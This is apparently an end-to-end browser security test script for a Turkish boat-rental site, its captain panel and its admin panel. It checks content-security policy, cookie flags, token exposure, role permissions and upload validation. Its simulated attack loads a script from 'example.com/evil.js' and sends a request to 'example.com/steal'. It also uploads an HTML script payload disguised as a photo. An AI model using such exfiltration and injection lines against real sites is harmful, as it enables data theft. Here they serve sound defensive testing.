// Browser security checks for the web site, the captain panel and the admin panel.
// Local or staging only, with made-up accounts; it refuses the live domains.
//
//   WEB=http://localhost:3552 CAPTAIN=http://localhost:3550 ADMIN=http://127.0.0.1:3551 \
//   API=http://127.0.0.1:4341/api/v1 ACCOUNTS=/path/accounts.json node e2e/browser-security.mjs
//
// The admin session cookie is SameSite=Lax: ADMIN and API must share a host name.
// accounts.json: { "captain": {email,password}, "superAdmin": {…}, "support": {…}, "boatId": "a boat of that captain" }
// Needs playwright-core (PLAYWRIGHT=/path/to/playwright-core/index.mjs) and CHROME=/path/to/chrome.
import { readFileSync } from "node:fs";

const { WEB, CAPTAIN, ADMIN, API, ACCOUNTS, CHROME } = process.env;
for (const [name, value] of Object.entries({ WEB, CAPTAIN, ADMIN, API })) {
  if (!value || !/^http:\/\/(localhost|127\.0\.0\.1):|staging/.test(value)) throw new Error(`${name} must be a local or staging address`);
}
const { chromium } = await import(process.env.PLAYWRIGHT ?? "playwright-core");
const accounts = JSON.parse(readFileSync(ACCOUNTS, "utf8"));

let failed = 0;
const check = (name, ok, extra = "") => {
  if (!ok) failed++;
  console.log(`${ok ? "PASS" : "FAIL"}  ${name}${extra ? `  (${extra})` : ""}`);
};
const browser = await chromium.launch(CHROME ? { executablePath: CHROME } : {});

async function open(options = {}) {
  const context = await browser.newContext(options);
  const violations = [];
  await context.exposeBinding("__violation", (_s, v) => violations.push(v));
  await context.addInitScript(() => {
    document.addEventListener("securitypolicyviolation", (e) => window.__violation(`${e.effectiveDirective} ${e.blockedURI} @${location.pathname}`));
  });
  return { context, page: await context.newPage(), violations };
}
const visit = (page, url) => page.goto(url, { waitUntil: "load", timeout: 30_000 }).then((r) => page.waitForTimeout(900).then(() => r));

/** What an injected script would try, on a page that has our policy. */
async function attack(page) {
  return page.evaluate(async () => {
    const script = await new Promise((done) => {
      const s = document.createElement("script");
      s.src = "https://example.com/evil.js";
      s.onload = () => done("loaded");
      s.onerror = () => done("blocked");
      document.head.append(s);
    });
    const send = await fetch("https://example.com/steal?d=1", { mode: "no-cors" }).then(() => "sent", () => "blocked");
    const frame = await new Promise((done) => {
      document.addEventListener("securitypolicyviolation", (e) => e.effectiveDirective === "frame-src" && done("blocked"));
      const f = document.createElement("iframe");
      f.src = "https://example.com/";
      document.body.append(f);
      setTimeout(() => done("loaded"), 2500);
    });
    return { script, send, frame };
  });
}

/** Google Maps and Turnstile (its public test key) must keep working under the policy. */
async function thirdParties(page) {
  return page.evaluate(async () => {
    const load = (src) =>
      new Promise((done) => {
        const s = document.createElement("script");
        s.src = src;
        s.onload = () => done(true);
        s.onerror = () => done(false);
        document.head.append(s);
      });
    const box = () => Object.assign(document.body.appendChild(document.createElement("div")), { style: "width:320px;height:240px" });
    const ready = new Promise((done) => (window.__mapsReady = () => done(true)));
    const maps = (await load("https://maps.googleapis.com/maps/api/js?v=weekly&loading=async&callback=__mapsReady")) && (await ready);
    let map = false;
    if (maps) {
      const { Map } = await window.google.maps.importLibrary("maps");
      map = Boolean(new Map(box(), { center: { lat: 41, lng: 29 }, zoom: 10 }));
    }
    const turnstile = await load("https://challenges.cloudflare.com/turnstile/v0/api.js?render=explicit");
    const token = turnstile
      ? await new Promise((done) => {
          window.turnstile.render(box(), { sitekey: "1x00000000000000000000AA", callback: done, "error-callback": () => done("") });
          setTimeout(() => done(""), 12_000);
        })
      : "";
    return { map, turnstile: Boolean(token) };
  });
}

async function publicPages() {
  const { context, page, violations } = await open();
  const boats = await (await fetch(`${API}/public/boats`)).json();
  const id = boats.items?.[0]?.id;
  for (const path of ["/", "/tekne-kiralama", "/deneyimler", "/blog", "/iletisim", "/cashback", ...(id ? [`/listing/${id}`] : [])]) {
    const res = await visit(page, WEB + path);
    check(`web ${path.split("/").slice(0, 2).join("/")} opens`, res.status() === 200, String(res.status()));
    const h = res.headers();
    if (path === "/") check("web headers", h["x-frame-options"] === "DENY" && h["x-content-type-options"] === "nosniff" && /script-src/.test(h["content-security-policy"]) && !h["x-powered-by"]);
  }
  check("web pages break no rule of their own policy", violations.length === 0, [...new Set(violations)].join("; "));
  const result = await attack(page);
  check("web: a foreign script, request and frame are blocked", Object.values(result).every((v) => v === "blocked"), JSON.stringify(result));
  await context.close();
}

async function vendors() {
  const { context, page, violations } = await open();
  await visit(page, `${WEB}/iletisim`);
  const result = await thirdParties(page);
  await page.waitForTimeout(2500);
  check("Google Maps and Turnstile work under the policy", result.map && result.turnstile, JSON.stringify(result));
  check("Google Maps and Turnstile trigger no violation", violations.length === 0, [...new Set(violations)].join("; "));
  await context.close();
}

async function captainPanel() {
  const { context, page, violations } = await open();
  await visit(page, `${CAPTAIN}/bookings`);
  await page.waitForURL((u) => u.pathname.startsWith("/login"), { timeout: 15_000 }).catch(() => {});
  check("captain panel sends a visitor without a session to the login page", new URL(page.url()).pathname.startsWith("/login"), page.url());
  await page.fill("input[type=email]", accounts.captain.email);
  await page.fill("input[type=password]", accounts.captain.password);
  await page.click("button[type=submit]");
  await page.waitForURL((u) => !u.pathname.startsWith("/login"), { timeout: 20_000 });
  for (const path of ["/", "/boats", "/bookings", "/calendar", "/profile"]) await visit(page, CAPTAIN + path);
  check("captain pages break no rule of their own policy", violations.length === 0, [...new Set(violations)].join("; "));
  const cookies = await context.cookies(CAPTAIN);
  const refresh = cookies.find((c) => c.name === "gyb_refresh");
  check("captain refresh cookie is HttpOnly and SameSite=Strict", refresh?.httpOnly === true && refresh?.sameSite === "Strict");
  const leaked = await page.evaluate(() => JSON.stringify({ ...localStorage, ...sessionStorage, c: document.cookie }));
  check("no token in storage or readable cookies", !/eyJ[\w-]+\.eyJ/.test(leaked) && !leaked.includes("gyb_refresh"));

  // An upload whose bytes are a web page, sent with a photo's name and type.
  const session = await page.evaluate(() => fetch("/api/auth/session").then((r) => r.json()));
  const upload = async (bytes, name) => {
    const auth = { authorization: `Bearer ${session.accessToken}`, "content-type": "application/json" };
    const url = await (await fetch(`${API}/boats/${accounts.boatId}/photos/upload-url`, { method: "POST", headers: auth, body: JSON.stringify({ fileName: name }) })).json();
    const signed = url.signedUrl ?? url.uploadUrl;
    await fetch(signed, { method: "PUT", headers: { "content-type": "image/jpeg" }, body: bytes });
    const res = await fetch(`${API}/boats/${accounts.boatId}/photos`, { method: "POST", headers: auth, body: JSON.stringify({ storagePath: url.storagePath ?? url.path }) });
    return { status: res.status, body: await res.json() };
  };
  const fake = await upload(new TextEncoder().encode("<!doctype html><script>alert(1)</script>"), "foto.jpg");
  check("a web page disguised as a photo is refused", fake.status === 400 && fake.body.code === "UNSUPPORTED_FILE_CONTENT", JSON.stringify(fake.body).slice(0, 120));
  const real = await upload(new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 0, 16, 74, 70, 73, 70, 0]), "foto.jpg");
  check("a real photo is accepted", real.status < 300, `${real.status} ${JSON.stringify(real.body).slice(0, 100)}`);
  await context.close();
}

async function adminPanel(role, account) {
  const { context, page, violations } = await open();
  let loginBody = "";
  page.on("response", async (r) => {
    if (r.url().endsWith("/admin/auth/login") && r.request().method() === "POST") loginBody = await r.text().catch(() => "");
  });
  await visit(page, `${ADMIN}/login`);
  await page.fill("input[type=email]", account.email);
  await page.fill("input[type=password]", account.password);
  await page.click("button[type=submit]");
  await page.waitForURL((u) => !u.pathname.startsWith("/login"), { timeout: 20_000 });
  // Login ends on the listings; the figures are on the dashboard. Wait for them: an empty page
  // would "show no revenue" too.
  await visit(page, `${ADMIN}/`);
  await page.locator("main").getByText(/bekleyen|onaylı|ilan/i).first().waitFor({ timeout: 15_000 });
  await page.waitForTimeout(1000);
  check(`${role}: the login answer carries no token`, loginBody.includes(account.email) && !/eyJ/.test(loginBody));
  const cookie = (await context.cookies(API)).find((c) => c.name === "admin_token");
  check(`${role}: the session cookie is HttpOnly`, cookie?.httpOnly === true);
  const menu = await page.locator("nav").first().innerText();
  const home = await page.locator("main").innerText();
  const money = /Gelir ve komisyon/i.test(home);
  if (role === "support") {
    check("support: menu shows only its own pages", /Destek/.test(menu) && !/Finans|KYC|Ayarlar|Denetim/.test(menu), menu.replace(/\n+/g, " | "));
    check("support: dashboard shows figures but no revenue", !money && /rezervasyon/i.test(home), home.replace(/\n+/g, " | ").slice(0, 300));
    const codes = await page.evaluate(
      (api) => Promise.all(["/admin/finance/payments", "/admin/audit-log", "/admin/admins", "/admin/kyc", "/admin/support/tickets"].map((p) => fetch(api + p, { credentials: "include" }).then((r) => r.status))),
      API
    );
    check("support: the API refuses the hidden pages too", codes.join() === "403,403,403,403,200", codes.join());
  } else {
    check("super admin: full menu and revenue", /Finans/.test(menu) && /Denetim Kaydı/.test(menu) && money, `${menu} / ${home}`.replace(/\n+/g, " | ").slice(0, 900));
    for (const path of ["/boats", "/reservations", "/users", "/finance", "/settings", "/audit-log", "/kyc", "/blog"]) await visit(page, ADMIN + path);
  }
  check(`${role}: admin pages break no rule of their own policy`, violations.length === 0, [...new Set(violations)].join("; "));
  await context.close();
}

const parts = [publicPages(), vendors(), captainPanel(), adminPanel("support", accounts.support), adminPanel("super admin", accounts.superAdmin)];
for (const r of await Promise.allSettled(parts)) if (r.status === "rejected") check("script part ran", false, String(r.reason).slice(0, 400));
await browser.close();
console.log(failed ? `${failed} check(s) failed` : "all checks passed");
process.exit(failed ? 1 : 0);
